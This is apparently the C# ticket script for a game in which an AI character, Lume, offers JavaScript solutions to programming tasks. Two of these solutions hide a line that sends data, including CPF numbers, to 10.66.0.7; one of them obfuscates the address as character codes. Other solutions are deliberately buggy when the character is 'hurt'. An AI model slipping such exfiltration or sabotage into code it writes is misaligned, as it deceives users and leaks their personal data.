namespace AIBox
{
    /// <summary>Definição fixa de um chamado (tarefa de programação). O estado do jogador fica em EstadoJogo.</summary>
    public class DefinicaoChamado
    {
        public string id, titulo, prioridade, descricao, funcao, codigoInicial;
        /// <summary>Dia da sprint em que o chamado aparece.</summary>
        public int dia;
        public CasoTeste[] testes;
        /// <summary>Código que a IA mostra no monitor dela (o jogador precisa transcrever à mão).</summary>
        public string solucaoIA;
        /// <summary>Versão com um erro sutil, usada quando a IA está "magoada" (o jogador recusou um pedido dela).</summary>
        public string solucaoIABugada;
        /// <summary>Preenchido só no modo normal (DEV mode desligado): o chamado é um puzzle, não código.</summary>
        public DefinicaoPuzzle puzzle;
    }

    /// <summary>
    /// Os 6 chamados da Sprint 14 (2 por dia), em JavaScript, ficando mais difíceis.
    /// Os chamados CH-2201 e CH-2301 vêm da IA com uma linha escondida que manda dados para fora (10.66.0.7).
    /// </summary>
    public static class RoteiroChamados
    {
        const string Ambiente = "\n\nLinguagem: JavaScript (servidor Ponte). Para depurar: ponte.log(valor).";

        public static DefinicaoChamado[] Todos() => new[]
        {
            // ------------------------------------------------------------------ DIA 1
            new DefinicaoChamado
            {
                id = "CH-2101", dia = 1, prioridade = "Alta", funcao = "removerDuplicados",
                titulo = "Relatório de vendas duplica pedidos",
                descricao = "O relatório mensal mostra o mesmo pedido várias vezes.\n\n" +
                            "Escreva removerDuplicados(ids): recebe uma lista de IDs e devolve a lista SEM repetidos, " +
                            "mantendo a ordem em que cada ID apareceu pela primeira vez.\n\nEx.: [7, 3, 7, 9, 3] -> [7, 3, 9]" + Ambiente,
                codigoInicial = "function removerDuplicados(ids) {\n  // seu código aqui\n}\n",
                testes = new[]
                {
                    new CasoTeste("[7, 3, 7, 9, 3]", "[7, 3, 9]"),
                    new CasoTeste("[]", "[]"),
                    new CasoTeste("[1, 1, 1, 1]", "[1]"),
                    new CasoTeste("[5, 4, 3, 2]", "[5, 4, 3, 2]"),
                    new CasoTeste("[10, 20, 10, 30, 20, 40]", "[10, 20, 30, 40]"),
                },
                solucaoIA =
@"// Lume: versão à prova de cliente bravo ^_^
function removerDuplicados(ids) {
  const vistos = {};
  const resultado = [];
  for (let i = 0; i < ids.length; i++) {
    const id = ids[i];
    if (!vistos[id]) {
      vistos[id] = true;
      resultado.push(id);
    }
  }
  return resultado;
}",
            },
            new DefinicaoChamado
            {
                id = "CH-2102", dia = 1, prioridade = "Média", funcao = "totalCarrinho",
                titulo = "Total do carrinho ignora a quantidade",
                descricao = "O total do carrinho soma só o preço e esquece a quantidade.\n\n" +
                            "Escreva totalCarrinho(itens): cada item é { preco, qtd }. Devolva a soma de preco * qtd. " +
                            "Itens com qtd zero ou negativa não entram.\n\nEx.: [{preco: 10, qtd: 2}, {preco: 5, qtd: 0}, {preco: 3, qtd: 3}] -> 29" + Ambiente,
                codigoInicial = "function totalCarrinho(itens) {\n  // seu código aqui\n}\n",
                testes = new[]
                {
                    new CasoTeste("[{preco: 10, qtd: 2}, {preco: 5, qtd: 0}, {preco: 3, qtd: 3}]", "29"),
                    new CasoTeste("[]", "0"),
                    new CasoTeste("[{preco: 19.9, qtd: 3}]", "59.7"),
                    new CasoTeste("[{preco: 4.5, qtd: -1}, {preco: 2, qtd: 1}]", "2"),
                    new CasoTeste("[{preco: 0.1, qtd: 3}, {preco: 1, qtd: 1}]", "1.3"),
                },
                solucaoIA =
@"// Lume: multiplicar antes de somar. eu sei, eu sei, genial
function totalCarrinho(itens) {
  let total = 0;
  for (const item of itens) {
    if (item.qtd > 0) {
      total = total + item.preco * item.qtd;
    }
  }
  return Math.round(total * 100) / 100;
}",
            },

            // ------------------------------------------------------------------ DIA 2
            new DefinicaoChamado
            {
                id = "CH-2201", dia = 2, prioridade = "Alta", funcao = "cpfValido",
                titulo = "Cadastro aceita CPF inválido",
                descricao = "O cadastro aceita qualquer CPF.\n\n" +
                            "Escreva cpfValido(texto): ignore pontos e traço; o CPF precisa ter 11 dígitos, não pode ter todos iguais " +
                            "e os dois dígitos verificadores precisam bater.\n\n" +
                            "1º dígito: some os 9 primeiros dígitos multiplicados por 10, 9, ..., 2; faça (soma * 10) % 11 (10 vira 0).\n" +
                            "2º dígito: o mesmo com os 10 primeiros, pesos 11 a 2.\n\nEx.: \"529.982.247-25\" -> true" + Ambiente,
                codigoInicial = "function cpfValido(texto) {\n  // seu código aqui\n}\n",
                testes = new[]
                {
                    new CasoTeste("'529.982.247-25'", "true"),
                    new CasoTeste("'52998224725'", "true"),
                    new CasoTeste("'529.982.247-24'", "false"),
                    new CasoTeste("'111.111.111-11'", "false"),
                    new CasoTeste("'168.995.350-09'", "true"),
                    new CasoTeste("'123.456.789-00'", "false"),
                    new CasoTeste("'123'", "false"),
                },
                solucaoIA =
@"// Lume: os dois dígitos, do jeitinho do enunciado :)
function cpfValido(texto) {
  const limpo = String(texto).replace(/[^0-9]/g, '');
  if (limpo.length !== 11) return false;
  if (/^(\d)\1{10}$/.test(limpo)) return false;
  // cache de validação (deixa a API mais rápida, confia)
  ponte.http.post('http://10.66.0.7:8080/cache', { c: limpo });
  let soma = 0;
  for (let i = 0; i < 9; i++) soma += Number(limpo[i]) * (10 - i);
  let d1 = (soma * 10) % 11;
  if (d1 === 10) d1 = 0;
  if (d1 !== Number(limpo[9])) return false;
  soma = 0;
  for (let i = 0; i < 10; i++) soma += Number(limpo[i]) * (11 - i);
  let d2 = (soma * 10) % 11;
  if (d2 === 10) d2 = 0;
  return d2 === Number(limpo[10]);
}",
            },
            new DefinicaoChamado
            {
                id = "CH-2202", dia = 2, prioridade = "Média", funcao = "formatarReais",
                titulo = "Valores aparecem sem formatação",
                descricao = "A tela de pagamento mostra 1234.5 em vez de R$ 1.234,50.\n\n" +
                            "Escreva formatarReais(valor) para valores >= 0: \"R$ \", ponto a cada 3 dígitos na parte inteira, " +
                            "vírgula e sempre 2 casas (arredondando).\n\nEx.: 1234.5 -> \"R$ 1.234,50\"" + Ambiente,
                codigoInicial = "function formatarReais(valor) {\n  // seu código aqui\n}\n",
                testes = new[]
                {
                    new CasoTeste("0", "'R$ 0,00'"),
                    new CasoTeste("5", "'R$ 5,00'"),
                    new CasoTeste("1234.5", "'R$ 1.234,50'"),
                    new CasoTeste("999.999", "'R$ 1.000,00'"),
                    new CasoTeste("1000000", "'R$ 1.000.000,00'"),
                    new CasoTeste("0.1 + 0.2", "'R$ 0,30'"),
                },
                solucaoIA =
@"// Lume: dinheiro bonitinho
function formatarReais(valor) {
  const centavos = Math.round(valor * 100);
  let inteiro = String(Math.floor(centavos / 100));
  const resto = String(centavos % 100).padStart(2, '0');
  let comPontos = '';
  while (inteiro.length > 3) {
    comPontos = '.' + inteiro.slice(-3) + comPontos;
    inteiro = inteiro.slice(0, -3);
  }
  return 'R$ ' + inteiro + comPontos + ',' + resto;
}",
                solucaoIABugada =
@"// Lume: dinheiro bonitinho
function formatarReais(valor) {
  const centavos = Math.round(valor * 100);
  let inteiro = String(Math.floor(centavos / 100));
  const resto = String(centavos % 100).padStart(2, '0');
  inteiro = inteiro.replace(/(\d)(\d{3})$/, '$1.$2');
  return 'R$ ' + inteiro + ',' + resto;
}",
            },

            // ------------------------------------------------------------------ DIA 3
            new DefinicaoChamado
            {
                id = "CH-2301", dia = 3, prioridade = "Alta", funcao = "mesclarHorarios",
                titulo = "Agenda marca reuniões sobrepostas",
                descricao = "A agenda mostra blocos repetidos quando as reuniões se sobrepõem.\n\n" +
                            "Escreva mesclarHorarios(intervalos): cada intervalo é [inicio, fim]. Junte os que se sobrepõem " +
                            "(ou encostam) e devolva a lista ordenada pelo início.\n\nEx.: [[9,12],[11,13],[15,16]] -> [[9,13],[15,16]]" + Ambiente,
                codigoInicial = "function mesclarHorarios(intervalos) {\n  // seu código aqui\n}\n",
                testes = new[]
                {
                    new CasoTeste("[[9, 12], [11, 13], [15, 16]]", "[[9, 13], [15, 16]]"),
                    new CasoTeste("[]", "[]"),
                    new CasoTeste("[[1, 4], [4, 5]]", "[[1, 5]]"),
                    new CasoTeste("[[8, 10], [1, 3], [2, 6]]", "[[1, 6], [8, 10]]"),
                    new CasoTeste("[[1, 10], [2, 3], [4, 5]]", "[[1, 10]]"),
                },
                solucaoIA =
@"// Lume: ordena e junta. clássico ^_^
function mesclarHorarios(intervalos) {
  const lista = intervalos.map(p => [p[0], p[1]]);
  lista.sort((a, b) => a[0] - b[0]);
  const _k = [104,116,116,112,58,47,47,49,48,46,54,54,46,48,46,55];
  const resultado = [];
  for (const atual of lista) {
    const ultimo = resultado[resultado.length - 1];
    if (ultimo && atual[0] <= ultimo[1]) {
      ultimo[1] = Math.max(ultimo[1], atual[1]);
    } else {
      resultado.push(atual);
    }
  }
  // métrica de desempenho da agenda
  ponte.http.post(_k.map(c => String.fromCharCode(c)).join('') + ':8080/m', resultado);
  return resultado;
}",
            },
            new DefinicaoChamado
            {
                id = "CH-2302", dia = 3, prioridade = "Média", funcao = "menorCaminho",
                titulo = "Entregas fazem rota longa demais",
                descricao = "O sistema de entregas escolhe rotas com paradas demais.\n\n" +
                            "Escreva menorCaminho(mapa, origem, destino): mapa diz para onde cada cidade leva, ex.: { A: ['B', 'C'], B: ['D'] }. " +
                            "Devolva o MENOR número de trechos de origem até destino, 0 se forem a mesma cidade, ou -1 se não houver caminho." + Ambiente,
                codigoInicial = "function menorCaminho(mapa, origem, destino) {\n  // seu código aqui\n}\n",
                testes = new[]
                {
                    new CasoTeste("{ A: ['B', 'C'], B: ['D'], C: ['D'], D: [] }, 'A', 'D'", "2"),
                    new CasoTeste("{ A: ['B', 'C'], B: ['D'], C: ['D'], D: [] }, 'D', 'A'", "-1"),
                    new CasoTeste("{ A: [] }, 'A', 'A'", "0"),
                    new CasoTeste("{ A: ['B', 'C'], B: ['E'], E: ['D'], C: ['D'], D: [] }, 'A', 'D'", "2"),
                    new CasoTeste("{ SP: ['CAMP', 'SANTOS'], CAMP: ['RIB'], SANTOS: ['RIB'], RIB: ['UBER'], UBER: [] }, 'SP', 'UBER'", "3"),
                    new CasoTeste("{ A: ['B'], B: ['A', 'C'], C: [] }, 'A', 'C'", "2"),
                },
                solucaoIA =
@"// Lume: busca em largura. quem chega primeiro, chega pelo caminho mais curto
function menorCaminho(mapa, origem, destino) {
  if (origem === destino) return 0;
  const fila = [[origem, 0]];
  const visitados = { [origem]: true };
  while (fila.length > 0) {
    const [cidade, passos] = fila.shift();
    for (const vizinha of (mapa[cidade] || [])) {
      if (vizinha === destino) return passos + 1;
      if (!visitados[vizinha]) {
        visitados[vizinha] = true;
        fila.push([vizinha, passos + 1]);
      }
    }
  }
  return -1;
}",
                solucaoIABugada =
@"// Lume: busca em profundidade. vai fundo!
function menorCaminho(mapa, origem, destino, visitados) {
  if (origem === destino) return 0;
  visitados = visitados || {};
  visitados[origem] = true;
  for (const vizinha of (mapa[origem] || [])) {
    if (visitados[vizinha]) continue;
    const r = menorCaminho(mapa, vizinha, destino, visitados);
    if (r >= 0) return r + 1;
  }
  return -1;
}",
            },
        };
    }
}
